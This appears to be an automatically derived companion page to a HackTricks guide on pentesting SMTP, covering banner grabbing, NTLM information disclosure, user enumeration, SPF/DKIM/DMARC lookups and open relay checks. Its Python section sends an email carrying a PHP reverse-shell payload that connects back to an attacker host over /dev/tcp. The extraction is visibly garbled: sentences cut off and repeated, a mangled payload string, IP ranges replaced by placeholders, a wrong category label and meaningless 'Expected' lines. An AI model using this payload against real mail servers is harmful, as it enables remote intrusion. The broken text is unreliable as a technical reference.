# 25,465,587 - Pentesting SMTP/s

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-88FDBB1E9C469CA6`
> Repository: shishirsub10/hacktricks
> Original path: network-services-pentesting/pentesting-smtp/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-smtp/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

The Simple Mail Transfer Protocol (SMTP) is a protocol utilized within the TCP/IP suite for the sending and receiving of e-mail. Due to its limitations in queuing messages at the recipient's end, SMTP is often employed alongside either POP3 or IMAP. These additional protocols enable users to store messages on a server mailbox and to periodically download them. In practice, it is common for e-mail programs to employ SMTP for sending e-mails, while utilizing POP3 or IMAP for receiving them. On systems based on Unix, sendmail stands out as the SMTP server most frequently used for e-mail purposes. The commercial package known as Sendmail encompasses a POP3 server. Furthermore, Microsoft Exchange

## Concept

The Simple Mail Transfer Protocol (SMTP) is a protocol utilized within the TCP/IP suite for the sending and receiving of e-mail. Due to its limitations in queuing messages at the recipient's end, SMTP is often employed alongside either POP3 or IMAP. These additional protocols enable users to store messages on a server mailbox and to periodically download them. In practice, it is common for e-mail programs to employ SMTP for sending e-mails, while utilizing POP3 or IMAP for receiving them. On systems based on Unix, sendmail stands out as the SMTP server most frequently used for e-mail purposes. The commercial package known as Sendmail encompasses a POP3 server. Furthermore, Microsoft Exchange

## Objective

Reproduce the documented solution for 25,465,587 - Pentesting SMTP/s and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Basic Information
- Banner Grabbing/Basic connection
- Banner Grabbing/Basic connection** (command 2)
- NTLM Auth - Information disclosure

## Tools

nmap, netcat, python, file, hydra, openssl, dig

## Phases

### analysis: **Basic Information**

The Simple Mail Transfer Protocol (SMTP) is a protocol utilized within the TCP/IP suite for the sending and receiving of e-mail. Due to its limitations in queuing messages at the recipient's end, SMTP is often employed alongside either POP3 or IMAP. These additional protocols enable users to store messages on a server mailbox and to periodically download them. In practice, it is common for e-mail programs to employ SMTP for sending e-mails, while utilizing POP3 or IMAP for receiving them. On sys

**Expected:** PORT   STATE SERVICE REASON  VERSION
25/tcp open  smtp    syn-ack Microsoft ESMTP 6.0.3790.3959

### analysis: **Banner Grabbing/Basic connection**

SMTP: SMTPS:

```bash
nc -vn  25
```

### analysis: **Banner Grabbing/Basic connection** (command 2)

SMTP: SMTPS:

```bash
openssl s_client -crlf -connect smtp.mailgun.org:465 #SSL/TLS without starttls command
openssl s_client -starttls smtp -crlf -connect smtp.mailgun.org:587
```

### analysis: NTLM Auth - Information disclosure

If the server supports NTLM auth (Windows) you can obtain sensitive info (versions). More info here. Or automate this with nmap plugin smtp-ntlm-info.nse

```bash
root@kali: telnet example.com 587
220 example.com SMTP Server Banner
>> HELO
250 example.com Hello [x.x.x.x]
>> AUTH NTLM 334
NTLM supported
>> TlRMTVNTUAABAAAAB4IIAAAAAAAAAAAAAAAAAAAAAAA=
334 TlRMTVNTUAACAAAACgAKADgAAAAFgooCBqqVKFrKPCMAAAAAAAAAAEgASABCAAAABgOAJQAAAA9JAEkAUwAwADEAAgAKAEkASQBTADAAMQABAAoASQBJAFMAMAAxAAQACgBJAEkAUwAwADEAAwAKAEkASQBTADAAMQAHAAgAHwMI0VPy1QEAAAAA
```

### analysis: Internal server name - Information disclosure

Some SMTP servers auto-complete a sender's address when command "MAIL FROM" is issued without a full address, disclosing its internal name:

Documented artifact:
220 somedomain.com Microsoft ESMTP MAIL Service, Version: Y.Y.Y.Y ready at  Wed, 15 Sep 2021 12:13:28 +0200 
EHLO all
250-somedomain.com Hello [x.x.x.x]
250-TURN
250-SIZE 52428800
250-ETRN
250-PIPELINING
250-DSN
250-ENHANCEDSTATUSCODES
250-8bitmime
250-BINARYMIME
250-CHUNKING
250-VRFY
250 OK
MAIL FROM: me
250 2.1.0 me@PRODSERV01.somedomain.com....Sender OK

### analysis: Automatic tools

Instantly available setup for vulnerability assessment & penetration testing. Run a full pentest from anywhere with 20+ tools & features that go from recon to reporting. We don't replace pentesters - we develop custom tools, detection & exploitation modules to give them back some time to dig deeper, pop shells, and have fun. {% embed url="https://pentest-tools.com/" %}

Documented artifact:
Metasploit: auxiliary/scanner/smtp/smtp_enum
smtp-user-enum: smtp-user-enum -M  -u  -t 
Nmap: nmap --script smtp-enum-users

### analysis: Sending an Email with Python

Pyhton code here

```python
from email.mime.multipart import MIMEMultipart
from email.mime.text import MIMEText
import smtplib
import sys

lhost = "127.0.0.1"
lport = 443
rhost = "{target_ip}"
rport = 25 # 489,587

# create message object instance
msg = MIMEMultipart()

# setup the parameters of the message
password = "" 
msg['From'] = "attacker@local"
msg['To'] = "victim@local"
msg['Subject'] = "This is not a drill!"

# payload 
message = ("& /dev/tcp/%s/%d 0>&1'); ?>" % (lhost,lport))

print("[*] Payload is generated : %s" % message)

msg.attach(MIMEText(message, 'plain'))
server = smtplib.SMTP(host=rhost,port=rport)

if server.noop()[0] != 250:
    print("[-]Connection Error")
    exit()

server.starttls()

# Uncomment if log-in with authencation
# server.login(msg['From'], password)

server.sendmail(msg['From'], msg['To'], msg.as_string())
server.quit()

print("[***]successfully sent email to %s:" % (msg['To']))
```

### analysis: Qualifiers

Each mechanism within the policy may be prefixed by one of four qualifiers to define the intended result: : Corresponds to a PASS result. By default, mechanisms assume this qualifier, making +mx equivalent to mx. ?: Represents a NEUTRAL result, treated similarly to NONE (no specific policy). ~: Denotes SOFTFAIL, serving as a middle ground between NEUTRAL and FAIL. Emails meeting this result are typically accepted but marked accordingly. : Indicates FAIL, suggesting that the email should be outri

```bash
dig txt google.com | grep spf
google.com.             235     IN      TXT     "v=spf1 include:_spf.google.com ~all"

dig txt _spf.google.com | grep spf
; > DiG 9.11.3-1ubuntu1.7-Ubuntu > txt _spf.google.com
;_spf.google.com.               IN      TXT
_spf.google.com.        235     IN      TXT     "v=spf1 include:_netblocks.google.com include:_netblocks2.google.com include:_netblocks3.google.com ~all"

dig txt _netblocks.google.com | grep spf
_netblocks.google.com.  1606    IN      TXT     "v=spf1 ip4:{target_ip}/24 ip4:{target_ip}/19 ip4:{target_ip}/20 ip4:{target_ip}/20 ip4:{target_ip}/18 ip4:{target_ip}/16 ip4:{target_ip}/21 ip4:{target_ip}/16 ip4:{target_ip}/17 ip4:{target_ip}/19 ip4:{target_ip}/19 ~all"

dig txt _netblocks2.google.com | grep spf
_netblocks2.google.com. 1908    IN      TXT     "v=spf1 ip6:2001:4860:4000::/36 ip6:2404:6800:4000::/36 ip6:2607:f8b0:4000::/36 ip6:2800:3f0:4000::/36 ip6:2a00:1450:4000::/36 ip6:2c0f:fb50:4000::/36 ~all"

dig txt _netblocks3.google.com | grep spf
_netblocks3.google.com. 1903    IN      TXT     "v=spf1 ip4:{target_ip}/19 ip4:{target_ip}/20 ip4:{target_ip}/19 ip4:{target_ip}/20 ip4:{target_ip}/19 ip4:{target_ip}/21 ip4:{target_ip}/20 ip4:{target_ip}/19 ip4:{target_ip}/16 ip4:{target_ip}/22 ~all"
```

### analysis: DKIM (DomainKeys Identified Mail)

DKIM is utilized to sign outbound emails, allowing their validation by external Mail Transfer Agents (MTAs) through the retrieval of the domain's public key from DNS. This public key is located in a domain's TXT record. To access this key, one must know both the selector and the domain name. For instance, to request the key, the domain name and selector are essential. These can be found in the mail header DKIM-Signature, e.g., d=gmail.com;s=20120113. A command to fetch this information might loo

```bash
dig 20120113._domainkey.gmail.com TXT | grep p=
# This command would return something like:
20120113._domainkey.gmail.com. 280 IN   TXT    "k=rsa\; p=MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA1Kd87/UeJjenpabgbFwh+eBCsSTrqmwIYYvywlbhbqoo2DymndFkbjOVIPIldNs/m40KF+yzMn1skyoxcTUGCQs8g3
```

### analysis: DMARC (Domain-based Message Authentication, Reporting & Conformance)

DMARC enhances email security by building on SPF and DKIM protocols. It outlines policies that guide mail servers in the handling of emails from a specific domain, including how to deal with authentication failures and where to send reports about email processing actions. To obtain the DMARC record, you need to query the subdomain \_dmarc

```bash
# Reject
dig _dmarc.facebook.com txt | grep DMARC
_dmarc.facebook.com.	3600	IN	TXT	"v=DMARC1; p=reject; rua=mailto:a@dmarc.facebookmail.com; ruf=mailto:fb-dmarc@datafeeds.phishlabs.com; pct=100"

# Quarantine
dig _dmarc.google.com txt | grep DMARC
_dmarc.google.com.	300	IN	TXT	"v=DMARC1; p=quarantine; rua=mailto:mailauth-reports@google.com"

# None
dig _dmarc.bing.com txt | grep DMARC
_dmarc.bing.com.	3600	IN	TXT	"v=DMARC1; p=none; pct=100; rua=mailto:BingEmailDMARC@microsoft.com;"
```

### analysis: **Open Relay**

When emails are sent, ensuring they don't get flagged as spam is crucial. This is often achieved through the use of a relay server that is trusted by the recipient. However, a common challenge is that administrators might not be fully aware of which IP ranges are safe to allow. This lack of understanding can lead to mistakes in setting up the SMTP server, a risk frequently identified in security assessments. A workaround that some administrators use to avoid email delivery issues, especially con

```bash
mynetworks = 0.0.0.0/0
```

**Expected:** shown below: For checking whether a mail server is an open relay (which means it could forward email from any external source), the nmap tool is commonly used.

### analysis: **Open Relay** (command 2)

When emails are sent, ensuring they don't get flagged as spam is crucial. This is often achieved through the use of a relay server that is trusted by the recipient. However, a common challenge is that administrators might not be fully aware of which IP ranges are safe to allow. This lack of understanding can lead to mistakes in setting up the SMTP server, a risk frequently identified in security assessments. A workaround that some administrators use to avoid email delivery issues, especially con

```bash
nmap -p25 --script smtp-open-relay {target_ip} -v
```

**Expected:** shown below: For checking whether a mail server is an open relay (which means it could forward email from any external source), the nmap tool is commonly used.

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `network-services-pentesting/pentesting-smtp/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-smtp/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
